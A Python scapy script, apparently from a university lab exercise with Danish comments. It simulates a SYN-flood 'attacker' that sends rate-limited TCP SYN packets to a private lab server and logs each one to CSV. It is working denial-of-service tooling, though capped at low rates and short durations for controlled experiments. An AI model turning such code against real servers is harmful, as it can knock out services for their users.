
import argparse
import csv
import time
from datetime import datetime
from pathlib import Path
from PacketBuilder import build_syn_packet
from scapy.all import TCP, send, IP
import random


SERVER_IP = "10.0.0.1"
SERVER_PORT = 5000

# Begrænsninger til kontrollerede eksperimenter
MAX_RATE = 50
MAX_DURATION = 120



def create_packet():
    packet = build_syn_packet(
        SERVER_IP,
        SERVER_PORT,
        source_port = random.randint(5000, 65535)
    )

    return packet

def send_packet(packet):
    try:
        send(packet, verbose=False) #indeholder ikke et loop, kunne have send(packet, loop=True, inter=0.1, verbose=False) for at sende flere pakker, men det er ikke nødvendigt her
        return True
    except OSError as error:
        print(f"System error: {error}")
        return False

    except ValueError as error:
        print(f"Invalid value: {error}")
        return False
    
def start_attack(attacker_id, duration, rate, log_dir):

    log_dir = Path(log_dir)
    log_dir.mkdir(parents=True, exist_ok=True)

    log_file = log_dir / f"attacker_{attacker_id}_log.csv"

    interval = 1.0 / rate
    start_time = time.perf_counter()
    end_time = start_time + duration
    next_Packet = start_time

    Packet_id = 0

    with open(log_file, "w", newline="") as file:
        writer = csv.writer(file)

        writer.writerow([
            "timestamp",
            "attacker_id",
            "packet_id",
            "source_port",
            "destination_port",
            "flags",
            "status"
        ])

        while time.perf_counter() < end_time:

            now = time.perf_counter()

            if now < next_Packet:
                time.sleep(min(next_Packet - now, end_time - now))
                continue

            Packet_id += 1

            packet = create_packet()

            packet_sent = send_packet(packet)

            if packet_sent == True:
                writer.writerow([
                    datetime.now().isoformat(),
                    attacker_id,
                    Packet_id,
                    packet[TCP].sport,
                    packet[TCP].dport,
                    str(packet[TCP].flags),
                    "SENT"
                ])
            else:
                writer.writerow([
                    datetime.now().isoformat(),
                    attacker_id,
                    Packet_id,
                    packet[TCP].sport,
                    packet[TCP].dport,
                    str(packet[TCP].flags),
                    "FAILED"
                ])


            next_Packet += interval

            # Undgå at indhente forsinkede requests i en burst
            next_Packet = max(next_Packet, time.perf_counter())

    print(f"{attacker_id} finished: {Packet_id} packets created")


if __name__ == "__main__":

    parser = argparse.ArgumentParser(
        description="Controlled SYN packet"
    )

    parser.add_argument("--attacker-id", type=str, required=True)
    parser.add_argument("--duration", type=float, required=True)
    parser.add_argument("--rate", type=float, required=True)
    parser.add_argument("--log-dir", type=str, required=True)

    args = parser.parse_args()

    if not (0 < args.rate <= MAX_RATE):
        parser.error(f"Rate must be between 0 and {MAX_RATE} packets/s")

    if not (0 < args.duration <= MAX_DURATION):
        parser.error(f"Duration must be between 0 and {MAX_DURATION} seconds")

    start_attack(
        args.attacker_id,
        args.duration,
        args.rate,
        args.log_dir
    )
